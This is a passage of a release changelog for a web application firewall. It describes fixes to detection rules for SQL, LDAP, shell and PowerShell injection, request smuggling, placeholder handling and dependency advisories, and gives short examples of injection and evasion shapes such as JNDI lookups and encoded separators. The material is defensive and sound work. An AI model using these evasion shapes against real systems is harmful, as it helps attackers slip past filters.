- **The Policies page flags stored trap-path and canary-trip client-risk weights at zero and offers Restore defaults or Keep them off.** Trap-path weight scores requests to decoy routes legitimate clients never ask for; canary-trip weight scores requests carrying a planted decoy credential. The notice explains what the two signals do and that they are off now. Only **Restore defaults** changes values (trap_path 8, canary_trip 100), through the normal policy save with a new revision, history row and `policy.saved` audit; **Keep them off** leaves the stored spec and revision untouched and remembers the choice per policy across restarts and administrators (`policy.client_risk_zero_kept` audit). The policy list adds `client_risk_zero_weights_notice` and `POST /api/policies/{id}/client-risk-zero-weights/keep-off` records the keep-off choice.
- **Upgrade note.** No stored policy is changed on upgrade or load. Schema 49 only adds the `policy_notice_decisions` table; affected policies stay exactly as stored until an operator chooses on the Policies page.

#### Correct request handling while an engine loads (#544)

- **Correct request handling while an engine loads.** `/readyz` answers 200 after the inspection engines of the enabled applications have loaded once after the start.

#### The Applications page renders policies that store empty lists as null (#540)


- **Seeded baseline policies no longer hide the Applications page behind a workspace error.** The baseline policy's network access lists are stored as `null` when empty; the overview and detail now treat absent lists as empty and show the policy's protection components. Previously a JavaScript error replaced the page with "Workspace unavailable".
- **Regression coverage.** The Applications fixture covers a baseline policy response with null lists, and the full Docker/Pebble browser suite passes end to end.

#### Policy editor tunes the trap-path and canary-trip client-risk weights (#508)


- **The Client risk scoring section now offers all seven signal weights the scorer accumulates.** Deception trap paths (default 8) and canary-credential trips (default 100) sit beside the original five with the same 0–100 bounds and layout, so an operator can tune or zero them per policy from the dashboard; a zero weight round-trips as a disabled signal and a saved custom weight is restored on reload. The section's help text names all seven signal classes.

#### Products of bracketed sums no longer count as LDAP filters (#491)

- **Exercise sheets and formulas pass by default.** The detection pack's rule 600010 matched `)(` in texts such as `(x+3)(x-3)` or `(x 2 + 1)(x - 1)`, and a lettered or numbered list marker at the start of a line such as `a)` or `2)` left parentheses unbalanced. Prose confirmation now treats a product of bracketed sums, a variable power typed after a space, and such a list marker as ordinary text; the hit stays in the evidence.
- **LDAP filters stay counted.** When rule 600010 matches, an assertion such as `(uid=kim)`, a filter with an operator or wildcard such as `(&(objectClass=person)(uid=*))` or `(|(cn=a)(cn=b))`, and `(mail=kim@example.com)` are never treated as ordinary text, also beside such a product.
- **Upgrade note.** Part of `managed_signatures.prose_confirmation`, on by default, also for existing policies with the detection pack. The hit stays in the rule IDs, and 600010 is listed in `prose_waived_rule_ids`. Setting the option to `off` restores the previous behavior, together with the rest of prose confirmation.

#### The Account link opens the Account page and unknown addresses open the Dashboard (#461)


- **The Account page is reachable from the sidebar again.** The page router did not accept `#account`, so the link fell through to the Certificates list and the password, two-factor and session settings could not be opened. `#account` now opens the Account page, marks its sidebar entry as current and sets the page title and breadcrumb.
- **An unknown address and the logo open the Dashboard.** An unrecognised hash opened Certificates; it now opens the Dashboard. Both the workspace logo and the sign-in page logo linked to Certificates and now link to the Dashboard.
- **Every sidebar link is covered by a browser fixture.** The new `tests/sidebar-routes-ui.cjs` suite (CI suite `sidebar-routes`) follows every link in the main navigation and checks its heading, current marker, page title and breadcrumb, then checks that an unknown address and both logos open the Dashboard.

#### the access spool drains past a deleted sealed segment (#409)


- **A record appended after kill-recovery is returned by the next read again.** Consuming the last record of a sealed segment unlinked the segment while the drain cursor still pointed at it; the next read resolved the cursor against a segment that no longer existed and reported the spool drained, so records in later segments — and everything appended after the restart on the same handle — never reached the database. `TestAccessSpoolKillRecovery` hit this once the child process had written enough to rotate, and the failure surfaced as an empty read for the post-recovery append. Unlinking the drained segment now moves the cursor to the next segment and the drain continues; deleting drained segments is unchanged.
- **The pending-events counter is restored on recovery.** The counter started at zero after a restart while the on-disk records were the replay backlog, so status reported 0 pending events with a full spool waiting, and the counter drifted negative as the replay drain consumed records. Opening the spool now sums the readable records' event counts, stopping at the first torn or corrupt record exactly where the drain's repair stops, so consume and repair subtract from a counter that holds those events.

#### the race suite's config-backup tests no longer time out at login (#378)


- **A configurable bcrypt cost for tests.** The `Config` gains `BcryptCost` (zero = the production default 12, unchanged for every deployment); the integration tests set the cheapest sound cost because a race-enabled build on a small runner measures a cost-12 hash pair at ~2.1 seconds — past the test clients' timeout while the package runs in parallel. No production timeout or hash cost changed; the unknown-username timing dummy keeps the production cost.

#### activity Load more cannot land a superseded filter's page (#357)


- **A Load-more request that is still in flight when the investigation filters change is dropped on arrival.** Its rows belong to the previous filter (appending them mixed two datasets in one table) and its cursor would have sent the next Load more into the previous filter's sequence, silently overwriting the fresh page's cursor. Both the access and audit lists take the guard.
- **The browser suite that covers this is deterministic now.** It previously waited only for the second-page rows to disappear, which the shell repaint a filter change triggers ("Loading workspace…") also satisfies — the wait could pass before the fresh request was issued, failing the suite about one run in three. The suite now waits for the fresh page's own rows, and a new section holds a Load-more response until the overlapping filter change has rendered, then asserts the superseded response lands nowhere (no rows, no cursor, no follow-up request).

#### held-out efficacy responses that are neither block nor allow fail the run (#330)


- **A held-out response outside the block statuses (403/413/400) and the 2xx/3xx allows now counts as unresolved and fails the efficacy run.** Before, a 5xx under host load counted every attack in the affected sets as missed and every benign case as allowed while the run still passed. Unresolved cases are named per set in the RESULT line, the markdown report and a FAIL line before a non-zero exit; block and allow counts are unchanged for runs without them. The classification lives in a shared import-safe module (tests/efficacy_heldout_status.py) with a Python self-test and a Go wrapper in the `go test ./...` bar.

#### Texts with ${name} placeholders are no longer refused (#305)


- **Notification templates, mail merges and translations pass by default.** Administrators type values like `Hi ${name}` or `finished after ${duration} s`; CRS read `${...}` as a shell expression (932130) and a PHP variable (933135), so saving such text was refused. The new `managed_signatures.template_confirmation` option (`on`, default, or `off`) does not count those two rules on an argument whose every value holds at least one placeholder that names something — `${name}` or `${a.b}`, a plain name or a dotted path — with every `$` of the value belonging to one; a value with no placeholder at all never qualifies.
- **Everything that can mean something still blocks.** Operators (`${x:-y}`), calls, brackets, nested placeholders, lookups such as `${jndi:…}`, names a shell or runtime fills (`${IFS}`, `${class}`, …), a bare `$HOME` word, and any hit beside a placeholder keep their weight, as does every other rule.
- **Evidence.** The hits stay in the rule IDs, are listed in `template_waived_rule_ids` and add the `template_confirmed` signal.
- **Separate cause.** Translation texts with ICU message syntax (`{count, plural, …}`) are still refused by 942550; that rule reads them as JSON operators and is a different cause (tracked separately).

### Security

#### Request limits are counted narrowest budget first (#1009)

- **Counting order.** A request is counted against the application-wide limits only after the client's own limits allow it, and the same order applies to the fingerprint and site-wide endpoint limits: the first budget that refuses a request stops every broader budget from being charged for it. A budget the request never reached reports no signal. Observe counts exactly like Block, and the shared Redis/Dragonfly backend applies the order in the same single atomic step, with unchanged key names and stored format, so replicas can be upgraded one at a time.

#### The inspection of text values in GraphQL requests covers more requests (#874)


- **More requests covered.** The text values of GraphQL requests are inspected whatever argument carries the request, and also when it is very large or not a complete document. The limits of the GraphQL reader now only decide which requests keep the reduced scoring.
- **Evidence.** `graphql_fields` names every argument whose text values were inspected.
- **Upgrade note.** No configuration change is needed. It applies to every policy with `graphql_confirmation` on, which is the default.

#### Text values in GraphQL requests are always inspected (#863)


- **Always inspected.** The string literals of every GraphQL document Aegis reads from a request argument — query string, form field, JSON body or batch element — are run through the attack detectors on their own, whether or not the argument confirmed and whatever the rest of the request matched.
- **Evidence.** `graphql_fields` now names every argument whose literals were inspected; `graphql_waived_rule_ids` and the `graphql_confirmed` signal still report the confirmed documents whose grammar weight was not counted toward the threshold.
- **Upgrade note.** No configuration change is needed. It applies to every policy with `graphql_confirmation` on, which is the default.

#### Stored time-limited exceptions keep loading after they end (#832)

- **Loading a stored configuration no longer depends on the current time.** A scoped exception whose end time has passed is carried by the configuration load the same way the engine already treats it — without effect — so refreshes, snapshot cache restores, canary snapshots and the protection status keep working, and a replica restarted on such a configuration becomes ready (#832).
- **Policy saves still bound newly written entries.** A newly added or re-dated scoped exception must still end in the future, within the same 30-day limit; an unchanged stored entry may be carried, and a rollback restores a stored revision as it was recorded (#832).

#### The compiled engine keeps the command rules' word continuation and the PowerShell rule's escape boundaries (#745)


- **A word that can start another command again keeps its weight when a command name follows.** The bundled OWASP CRS v4.32.0 narrowed the continuation its Unix command rules (932220–932350) accept after the words that start another command ("command", "env", "eval", "time", "watch"): only option-like words could follow before the next separator, so values that combine one of those words with a later command name stopped scoring and passed with no rule firing. The compiled engine now restores the earlier continuation — a separator and any further text — in its own view of the rule files, the way it already restores the PowerShell rule's boundary for 932120 (issue #685): the stored set bytes, digest, rule ids and the confirmation behavior stay unchanged. The sentence checks keep setting the ordinary words aside where the rest of a line reads as plain text, so job advertisements and prose with "time", "watch" and "command" keep passing.
- **The PowerShell rule reads its command names behind a written-out escape and behind a twice-encoded separator.** 932120's t:cmdLine transform drops the backslash of a written-out escape before the rule's pattern runs, and a percent-encoded separator can reach the rule still encoded once more. The compiled engine's patched boundary now accepts the letter that remains of such an escape — also of an escaped code point or an octal escape, and of a form feed or vertical tab where a command can start — in front of every name the rule lists, and a percent-encoded separator once or twice encoded; names inside ordinary words, glued to a plain word or behind a hyphen keep their plain boundary and still do not match.
- **Evidence and measurement.** Engine tests cover the restored shapes and fail without the change; the stored rule-set bytes are asserted unchanged. A generated comparison of 36,288 values that combine starter words, separators and command names, run against engines compiled from CRS v4.30.0 and v4.32.0: the same 35,164 values are blocked on both — nothing the earlier rule set blocked is lost, and nothing new is blocked. A second comparison of 8,448 values that place a written-out escape or an encoded separator in front of each name of the PowerShell rule: every value the earlier rule set refused through that rule is refused again, while names glued to a plain word or a hyphen stay allowed, as the newer rule set intends. The recorded held-out values replayed in nine forms: every attack form the update lost is refused again, and every benign case that passed before still passes. Full efficacy run (`tests/efficacy.py`) of the release candidate v1.0.0-rc8: all 2,250 held-out attacks are blocked, the `command-starters` set blocks 7/7 attacks with 3/3 benign look-alikes allowed, the `escaped-command-names` set blocks 11/11 attacks with 7/7 benign look-alikes allowed, and 40 of the 747 requests in the legitimate corpus are refused.
- **Upgrade note.** No configuration change is needed. Setting `managed_signatures.prose_confirmation` to `off` counts every hit as before.

#### SQL comment signs directly behind a closed quoted value are refused (#681)


- **A quote that ends a value and is directly followed by a SQL comment sign is refused.** Detection pack rule 600170 (class `sql-comments`) scores the shape on every target the detectors see: query, form, JSON and multipart values, cookies and XML. The sign may be `--` with anything or nothing behind it, `#`, or `/*`, behind a single or a double quote, after letters, digits and the other characters a value can end with. The weight always counts toward the inbound threshold, with prose confirmation on or off.
- **Ordinary text keeps passing.** Markup attributes (`href="#returns"`), structured values (`{"color":"#fff"}`, `["#fff","#000"]`), call arguments and CSS fragment URLs in code snippets (`find('#id')`, `url('#accent')`), a quoted string at the start of a markup text node (`<p>'#fff' is a colour</p>`) and quoted labels open the quote in front of the sign, after `=`, `:`, `,`, `[`, `{`, `(`, `>` or white space; prose keeps white space around dashes (`'no' -- and left`). The rule requires a character none of those in front of the quote, and the sign directly behind it, so an opening quote never matches. Markdown headings, contractions and quoted speech with spaced dashes stay accepted.
- **Documented limit.** A comment sign behind a quote that follows white space or one of the opener characters, or behind a quote at the start of a value, cannot be told from an opening quote in ordinary text and stays uncovered, and so does a value that ends in one of the opener characters directly before the quote; the held-out set records the shapes with the reason.
- **Recorded refusal class.** A quote directly behind `/`, `-` or `.` reads as a value that ends in that character, not as an opening quote, and stays refused; a sign directly behind a word or a closing quote without white space (an elision in front of a hashtag, `n'#actu`; a dash directly behind a quotation, `he said 'no'--and left`) cannot be told from the refused shape by shape alone and stays refused with it.
- **Evidence and measurement.** Engine tests send the shape as query, form, JSON and multipart values and are refused with rule 600170 in the rule IDs, not waived with prose confirmation on or off; close ordinary-text look-alikes, including markup attributes, structured values, call arguments, CSS fragment URLs and markup text nodes, stay accepted in the same placements. Held-out replay (`tests/efficacy.py --heldout-only`): the `sql-comments` set blocks 23/23 attacks with 0/19 benign blocked, and the whole held-out set blocks every recorded attack (the previously recorded miss in `natural-language` now blocks) with no new refusal. The full efficacy run gives 672/675 attacks blocked (99.6%), 45/847 legitimate corpus requests refused (5.3%) and 7/141 GoTestWAF benign probes blocked, with no request refused by rule 600170.
- **Upgrade note.** Policies that follow the official feed receive detection pack rule 600170 on the next refresh; no configuration change is needed.

#### Tighten-only policy saves keep working as the stored policy ages (#619)

- **A tighten-only key can keep saving a policy after the engine stops honoring part of its stored state.** The stored policy a tighten-only save is compared against is now resolved the way the engine reads it at save time, so a stored setting the engine has already stopped honoring neither blocks an unchanged or tightened save nor counts as one the policy already carries: dropping it is accepted, and re-adding it follows the rules for newly added settings, including the key's caps (#619).
- **The stored policy a tighten-only save is compared against resolves from the snapshots the policy itself carries.** A rule refresh on the save can only resolve the incoming side from the live library; the stored side always reads its own snapshots, so a refresh cannot change what the comparison accepts (#619).

#### Management write authorization reads each request as its handler does (#618)


- **Management writes are authorized against the whole request.** The check that runs in front of every management write decodes the request with the handler's own request type and rules, so the target that is authorized and the target that is stored are always the same, however the request names it, including a revision a rollback restores. Requests outside the caller's authority are refused with 403 before any handler runs, on the dashboard path and on the automation path alike.
- **Impact simulations cover the caller's own authority.** `simulate_rule_impact` samples recent traffic, evaluates test payloads and reports composed client stacks inside the caller's authority only; a test payload naming anything outside it is not evaluable and cannot contribute to a receipt.

#### Tighten-only policy saves compare the whole policy (#606)

- **A tighten-only key now saves a policy as a whole.** Every policy save from a tighten-only key is compared against the stored policy as one unit: settings outside the managed signature block — the policy's name and description, its community protections and every other field — must arrive exactly as stored, and the stored policy is resolved through the same normalization the incoming save passes, so unchanged saves and permitted tightenings of the built-in policies with community protections are accepted (#606). Scoped exclusions the policy already carries may be kept or shortened; a scope that is new to the policy still needs an expiry inside the key's cap.

#### Stacked policies keep client risk enforcement (#603)

- **Stacked policies keep client risk enforcement.** A client scope that stacks several policies enforces the client risk tier ladder when a contributing policy in Block mode enforces it. A member in Observe or Off mode contributes its scoring settings — weights, thresholds, half-life, block duration and escalation — like every enabling member, but never raises the scope to enforcing: the ladder stays observe until a Block member enforces it.

#### Complete SQL statements behind a semicolon are refused (#602)


- **Statements behind a semicolon block by default.** Detection pack rule 600152 reads a statement verb behind a semicolon, and the shared statement check of #524 decides whether the text behind the semicolon is a complete statement that a database would accept, with nothing behind it but a further clause of that statement, a semicolon, a comment or the end of the value. A verb with an object word alone is not complete, so ordinary sentences with a semicolon keep their requests; where the check cannot tell ordinary text from a statement, and for text the check cannot read as it was sent, the weight counts.
- **Names in other scripts are read as names.** The statement reader treats bytes from 0x80 on as part of a word, as the supported databases do inside identifiers, so a table, column or grantee name with such bytes counts as a name.
- **Declared SQL fields keep their requests.** The `sql` field-declaration content type leaves out the weight of the pack's SQL statement rules (600140, 600150, 600151, 600152) with the 942 family, so an operator-declared SQL field still accepts multi-statement schema and migration text.
- **Evidence and measurement.** Engine tests refuse the recorded statements in form, JSON and query values and keep ordinary sentences with a semicolon accepted with the rule's weight listed in `prose_waived_rule_ids`. Held-out replay (`tests/efficacy.py --heldout-only`): the set `semicolon-statements` blocks 18/18 attacks with 0/7 benign blocked; every other held-out set keeps its exact result, and the whole held-out corpus blocks 2180/2181 attacks with 83/1749 benign blocked.
- **Upgrade note.** Policies that follow the official feed receive detection pack rule 600152 on the next refresh; no configuration change is needed. Setting `managed_signatures.prose_confirmation` to `off` counts every hit as before.

#### Waived string literals are inspected in batches under the argument limit (#591)


- **Confirmed GraphQL string literals, upload file names, OData strings and decoded values are inspected in batches that each stay under the policy's argument limit.** A pass that would need more than sixteen batches records inspection `literal_limit` and rejects in Block; Observe records the marker and continues. The bound is listed in `docs/resource-limits.md`.

#### Verified-crawler reverse DNS matches the vendor's domain on label boundaries (#587)

- **A reverse-DNS name now verifies a crawler claim only when it is the vendor's own domain or a subdomain of it, with the label boundary respected, and the forward lookup still confirms the address.** Published-range verification is unchanged, and genuine crawler names verify exactly as before.

#### Coraza inspection engine updated to v3.9.0 with whole-value rule anchors (#527)


- **The inspection engine is upgraded to v3.9.0.** `github.com/corazawaf/coraza/v3` moves from v3.8.2 to v3.9.0, which fixes 18 published advisories (1 high, 17 medium) in the multipart, XML and JSON body processors, operators, transformations, variables, rule flow control and the audit log; see the [v3.9.0 release notes](https://github.com/corazawaf/coraza/releases/tag/v3.9.0) and the [published advisories](https://github.com/corazawaf/coraza/security/advisories). The recommended configuration bundle (`coraza-coreruleset/coraza/v3`) moves to v3.9.0 with its stricter multipart rules and upload-file limit; the bundled CRS rule set stays at v4.30.0.
- **Line anchors now mean the whole value, as ModSecurity and CRS expect.** `^` and `$` in `@rx` no longer match at each line break; patterns that need per-line matching write `(?m)`. The Go exceptions that repeat rule patterns compile with the engine's whole-value anchors, the existing detection pack patterns were checked (the UNC path rule keeps a per-line end boundary with `(?m)`), and a new detection pack rule (`600140`) repeats the statement branch of CRS 942360 with `(?m)` so SQL statements on later lines stay refused; the task and list waivers follow it. The engine's SERVER_NAME normalization and once-decoded `REQUEST_URI` were checked against Aegis's own host normalization and rule targets.
- **Advisory regressions covered.** Request-level regression tests cover the multipart parsing cases, the upload file limit, keyed uploaded-file targets, XML and JSON body values, the hex phrase notation, base64/jsDecode/htmlEntityDecode transformations, and a host-scoped rule. The audit-log and removed-skipAfter-target advisories do not touch Aegis's configuration and are documented in the pull request. The folded-spelling exclusion/field-declaration gap is tracked by #530.
- **Upgrade note.** Rebuilding the image picks up the patched engine; no Aegis configuration change is needed. A detection file or feed rule of your own that uses `@rx` with `^` or `$` changes to whole-value matching after the update: write `(?m)` in the pattern to restore per-line matching, or adjust the anchors. Rules matching encoded text in `REQUEST_URI` should use `REQUEST_URI_RAW`, and rules comparing `SERVER_NAME` should use the lower-case host without port. See [update notes](docs/updating.md#coraza-v390-inspection-changes).

#### Coraza inspection engine updated from v3.8.1 to v3.8.2 (99 security advisories) (#526)


- **The inspection engine is upgraded to the security release.** `github.com/corazawaf/coraza/v3` moves from v3.8.1 to v3.8.2, which fixes 99 published advisories (4 high, 94 medium, 1 low) across the body processors, the HTTP middleware, argument and variable handling, operators, transformations, rule flow control, multiphase evaluation, the SecLang parser and the audit log; see the [v3.8.2 release notes](https://github.com/corazawaf/coraza/releases/tag/v3.8.2) and the [published advisories](https://github.com/corazawaf/coraza/security/advisories), including [GHSA-5jw3-qm44-qcxx](https://github.com/corazawaf/coraza/security/advisories/GHSA-5jw3-qm44-qcxx), [GHSA-wfgm-rqhm-7g2r](https://github.com/corazawaf/coraza/security/advisories/GHSA-wfgm-rqhm-7g2r) and [GHSA-27h8-q3p9-wx4g](https://github.com/corazawaf/coraza/security/advisories/GHSA-27h8-q3p9-wx4g). The bundled CRS rule set (v4.30.0) and recommended configuration stay at their current versions. `github.com/corazawaf/libinjection-go` moves to v0.3.7, and the `golang.org/x` modules Coraza requires move with it.
- **Waivers follow the literal argument name and the reported XML name.** Waivers that recognise an XML element match now use the `XML` variable name the engine reports for it since this release (it reported `REQUEST_XML` before) and keep refusing attribute values. Argument-keyed confirmations and declared rich-text fields apply only when the request holds exactly that argument name; when any argument collection of the request also files a folded spelling under the same PHP-style name, no declaration applies, whatever placement it names, and the lookup fails closed. Policy scoped-exclusion parameters still exempt only the literal name against rules over all arguments.
- **Upgrade note.** No configuration change and no Aegis API change; rebuilding the image picks up the patched engine. Operators should upgrade, since several advisories let request content reach an application without inspection.

#### Statements behind a number after words and level-1 statement verbs are refused when complete (#524)


- **Statements behind a number after words are refused only when complete.** Rule 942360 and detection pack rule 600140 read a statement verb only at the start of a line behind non-letter characters, so ordinary words before the number could hide a statement. Detection pack rule 600150 now reads a statement verb behind a number that follows a word on the same line, and the shared statement check decides whether the text behind the number is a complete statement that a database would accept, with nothing behind it but a further clause of that statement, a semicolon, a comment or the end of the value. A verb with an object word alone is not complete, and a clause counts only with its operand, so ordinary text that names a clause stays accepted; an UPDATE assignment counts only with its column, `=` and a value, and a select list without FROM counts only with complete items, including a comma list and a further UNION clause; `#` starts a comment like `--` and `/* */`. Incomplete short forms and complete statements that read like ordinary text stay as documented limits.
- **Level-1 statement verbs behind a number follow the same rule.** GRANT, EXEC, MERGE and BACKUP run no rule at paranoia level 1, so a plain statement behind a number passed at the default level. Detection pack rule 600151 covers them behind a number in any placement, with USE and SHUTDOWN behind a number only at the start of a value. The shared statement check refuses them only as complete statements; incomplete short forms and complete statements that read like ordinary text stay as documented limits.
- **The shared statement decision follows both rules.** The prose and structured-text waivers ask the same complete-statement check for 600150 and 600151 as for 942360 and 600140. Where the place cannot tell ordinary text from a statement the weight does not count; when in doubt the weight counts.
- **Numbered steps with a keyword object stay refused.** Steps whose object word is an SQL keyword remain refused, as the accepted trade-off recorded in #518. Learning such words as task objects would also accept forms that can continue a statement.
- **Evidence and measurement.** Engine tests send complete statements behind a number after words as form, JSON and query values, and level-1 verb statements behind a number, at paranoia level 1; all are refused with rule 600150 or 600151 in the rule IDs and not waived, also with a semicolon or comment behind them. Ordinary sentences behind a word and a number stay accepted in form, JSON and query requests and are recorded in the held-out set, including further product version, step, page, room, vehicle, medical, legal, union and update text and every statement verb with an ordinary word; incomplete short forms are recorded as a documented limit. Held-out replay (`tests/efficacy.py --heldout-only`): `number-statements` blocks 403/403 attacks with 0/797 benign blocked; the whole held-out set blocks 2150/2151 attacks with 84/1711 benign blocked and no new refusal. The full efficacy run gives 672/675 attacks blocked (99.6%), 41/747 legitimate corpus requests refused (5.5%), and 7/141 GoTestWAF benign probes blocked, with no request refused by rules 600150 or 600151.
- **Upgrade note.** Policies that follow the official feed receive detection pack rules 600150 and 600151 on the next refresh; no configuration change is needed. Setting `managed_signatures.prose_confirmation` to `off` counts every hit as before.

#### SQL statements behind a plain number are refused again (#518)


- **Statements behind a number block by default.** Rule 942360 reads a verb such as Create, Select, Update, Delete, Insert, Drop, Alter or Truncate behind a number, a list marker or an empty line as the beginning of an SQL statement, but the sentence exception (plain prose) and the list exception (multi-line notes) left its weight out when the value held only words, numbers and sentence punctuation. A statement made of plain words therefore passed on one line, on the next line, behind `1.`, `- 5` and a list of numbers. Every exception that can leave out the weight of 942360 now asks one shared decision: the weight is left out only when every verb at a place the rule matches is a task such as `1. Create an account` and none can begin a statement. When in doubt the weight counts.
- **The other SQLi rules share the decision.** The prose and list exceptions also leave out the other SQLi rules of the family (942200, 942260, 942361, 942362, 942380, 942480). A value that begins a statement behind a number with a verb that 942360 does not name, such as Grant, Exec, Merge, Backup, Use or Shutdown, is no longer waived for those rules either.
- **Ordinary steps still pass.** Numbered steps, task lists and prose such as `1. Create an account` and `1. Update the opening hours` keep their waiver and stay in the rule IDs and `prose_waived_rule_ids`. Shorter list items that the task check does not confirm, such as `+ Update prices for 2027`, can now be refused; no new exception was added for them.
- **Evidence and measurement.** The engine measured through the default policy: the legitimate corpus stays at 72/747 refused before and after, with no newly refused request. Held-out sets: 63 previously passing attacks in the new `number-statements` set (every attack case of `list-verb-items` from #496, 224/287 before to 287/287 after), no attack lost on any set. Three benign look-alikes are newly refused: `list-search-text` benign blocked 5/12 to 7/12 (`ben-list-shopping`, `ben-list-international`) and `list-verbs` benign blocked 5/18 to 6/18 (`ben-plus`).
- **Upgrade note.** On by default for every policy with managed signatures, including existing ones, with no configuration change. Setting `managed_signatures.prose_confirmation` to `off` restores the previous threshold behavior for SQLi rules by counting every hit.

#### Multipart bodies with many small parts are bounded before parsing (#516)

- **Multipart requests are capped at the policy's argument limit in parts.** Every part, field or file, is counted in a streaming pass before the engine parses the body. A body past the cap is rejected in Block with rule 200005 and the `argument limit N exceeded` reason, and in Observe it is forwarded unparsed with inspection `multipart_limit` and the same recorded denial. A 12,000-part, 960,945-byte body previously allocated tens of MiB per request and drove process RSS toward the 2 GiB container limit; the guard test keeps a sub-1 MiB, 12,000-part request under 32 MiB per request (measured about 3 MiB in Block and 6 MiB in Observe).
- **Measured bound documented.** The part limit and the pre-scan allocation ceiling are listed in `docs/resource-limits.md`, with the behavior in `docs/body-inspection.md`.

#### Incomplete bundle restores leave applications disabled until their security dependencies return (#410)


- **Restored applications wait for their certificate key and access gate.** An application restored from a configuration bundle without its certificate private key or its access gate is saved disabled in a recovery-pending state and serves no traffic on HTTP or HTTPS. The import result lists each missing dependency per application with how to restore it; restoring the key or reconfiguring the gate clears it, and enabling without it is refused with 409. `GET /api/sites` carries the read-only `recovery_pending` and `recovery_dependencies` checklist, and the dashboard shows it on the application page and in the System configuration-backup result.
- **Waiving a missing dependency is a separate audited action.** `POST /api/sites/{id}/recovery/waive` with a reason and the pending kinds lets an application exported enabled serve without its missing item (plain HTTP when the certificate has no key, or no access gate), audits each waiver as `site.recovery_waived` with the administrator and reason, and turns off HTTPS redirect when a keyless certificate is waived. Without a waiver nothing is served.
- **Bundle version 2.** Exports now record each application's `access_required` marker so a restore can detect a missing login gate. Version 1 bundles still import; they carry no marker, so re-export from the source deployment before restoring to detect gates.
- **Upgrade note.** Schema 45 adds `sites.recovery_pending` and `sites.recovery_dependencies` with safe defaults; existing rows are unaffected and the sealed snapshot cache format is unchanged. A complete PostgreSQL restore with the original encryption key is unaffected and remains the recommended recovery method.

#### Trusted-proxy identity audit, PROXY protocol support and verified-identity coverage (#401)


- **PROXY protocol support for TCP load balancers.** Setting `PROXY_PROTOCOL=true` makes the public HTTP and HTTPS listeners require a PROXY protocol v1 or v2 header on every connection and read it before TLS and HTTP; a missing, malformed or oversized header closes the connection before any request is parsed. The claimed client address is honoured only when the connection peer is in the application's trusted-proxy list, exactly like a forwarded header, and the management listener is never wrapped. A header that names no client address (v1 `UNKNOWN`, v2 `LOCAL`, or an unspecified address family) leaves the transport peer as the identity, ineligible for CIDR exemptions, without reading the client-address header. `X-Forwarded-Proto` on a PROXY protocol connection is read only when the claim's own hop is a trusted proxy; where the claim supplied the client or named no address, the protocol comes from Aegis's own TLS state, so a client cannot claim HTTPS. The flag defaults to off.
- **Application sign-in access rows use the verified client address.** Requests that stop at the application access gate now record the trusted-proxy-resolved address on their access rows instead of the transport peer, matching the identity the sign-in throttle already used.
- **Trusted-proxy identity coverage.** Tests pin the default of no trust, spoofed headers from untrusted peers, multi-hop chains, malformed and oversized values, IPv6 and IPv4-mapped addresses, mixed `X-Forwarded-For` and `Forwarded`, proxies that append instead of replace, and the verified address as used by upstream forwarding, rules, rate limits, bot scoring, client risk, geolocation, connection limits, captured evidence and access rows; deployment guidance adds Cloudflare, AWS load balancer and nginx examples.
- **Upgrade note.** None required: `PROXY_PROTOCOL` defaults to off and existing header settings behave as before. Enable it only on replicas behind a TCP load balancer that sends the header, because headerless connections are refused while it is on.

#### Ambiguous request framing is rejected before forwarding (#399)

- **Ambiguous framing is rejected, never guessed.** A request carrying both `Content-Length` and `Transfer-Encoding`, more than one `Content-Length` header, or an obsolete folded header line is answered with `400 Bad Request` at the listener, before `net/http` resolves the framing, on the HTTP and HTTPS listeners, including HTTP/1.1 traffic on an h2-negotiated TLS connection and header blocks up to the server's effective read limit. The accepted request bytes are forwarded unchanged; a rejection pipelined behind an accepted request follows that request's flushed response.
- **HTTP/2 downgrade and field cases are covered.** Requests with conflicting or malformed HTTP/2 `content-length`/`transfer-encoding` headers, CR/LF in header values or `:path`, and field-parsing shapes (duplicate and semicolon query/form parameters, percent escapes, JSON duplicates and comments, multipart boundaries, `filename*` and charsets) are exercised against Go `net/http`, Node and nginx reference upstreams.
- **Parser-differential harness.** `tests/request-smuggling.py` runs 79 recorded raw cases (37 framing, 13 HTTP/2 downgrade, 29 field differentials) through a built gateway image in an isolated Compose project, using documentation hosts only, and runs in CI after the image build. Its findings are tracked in follow-up issues #510 (unparseable query dropped on forward), #511 (urlencoded form parsing differs between Go and WHATWG/Node) and #512 (multipart `filename*` decoding when `filename` is also present).
- **Documented guarantees.** `docs/request-framing.md` states what Aegis rejects, accepts, normalises and forwards for request framing and field parsing, and how the harness classifies rejected, normalised and differential cases.

#### detection pack rules percent-decode body values (#222)


- **Pack rules now run `t:urlDecodeUni`, closing the encoded-body bypass.** The detection pack's 20 rules matched raw `ARGS`, `ARGS_NAMES` and `REQUEST_BODY` values with `t:none`. Query and form values arrive already percent-decoded by the parsers, but placements no parser decodes — multipart parts, JSON strings, text bodies — reached the regexes still encoded, so a payload sent percent-encoded there matched nothing. That is exactly how the two remaining efficacy-suite misses were sent: GoTestWAF's URL encoder (`url.PathEscape`) plus its HTMLMultipartForm placeholder writes the encoded payload into a multipart field. `urlDecodeUni` is the transform CRS itself applies to these targets, so the pack now sees the same decoded view CRS sees: values are decoded for matching only, stored collections are untouched, and the #217 decoded-prose false-positive waivers keep operating on raw values. Benign look-alikes sent the same way (percent-encoded prose, help text naming `--exec`) stay allowed — the anchored regexes still do not match prose.
- Held-out additions (`code-exec-args`, add-only): six percent-encoded attack cases across JSON and multipart placements and three percent-encoded benign look-alikes, plus a walker-level regression test (`TestDetectionPackEncodedPlacements`) covering multipart, JSON and text placements for all three families.

#### go-jose bumped to v4.1.9, closing three reachable vulnerabilities on the OIDC sign-in path (#201)


- **The JOSE library behind OIDC sign-in is patched.** `govulncheck` reported three vulnerabilities the code reaches through the application-access OIDC verifier (`finishOIDC` → `IDTokenVerifier.Verify`), all in `github.com/go-jose/go-jose/v4` v4.1.4: GO-2026-6810 (denial of service parsing JWKs with RSA keys), GO-2026-6812 (stack exhaustion parsing deeply nested JSON) and GO-2026-6813 (panics in JSON parsing and CBC-HMAC processing). An OIDC provider's discovery or JWKS response, or a token presented at sign-in, reaches those parsers. The module is bumped to v4.1.9, which fixes all three plus five further upstream advisories (JWK thumbprint RSA validation, embedded unexported JSON fields, header presence detection, RSA size limits in certificate verification, and JWE/JWS recipient and signature caps) and restores `OpaqueSigner` support for unrecognized public key types lost in v4.1.5. `govulncheck ./...` now reports zero reachable vulnerabilities.
- **Upgrade note.** No configuration change and no Aegis API or behavior change; rebuilding the image picks up the patched library. Operators running the previous build should upgrade, since the affected path is the public sign-in flow.

#### XML external entities and external DTDs are refused (#160)


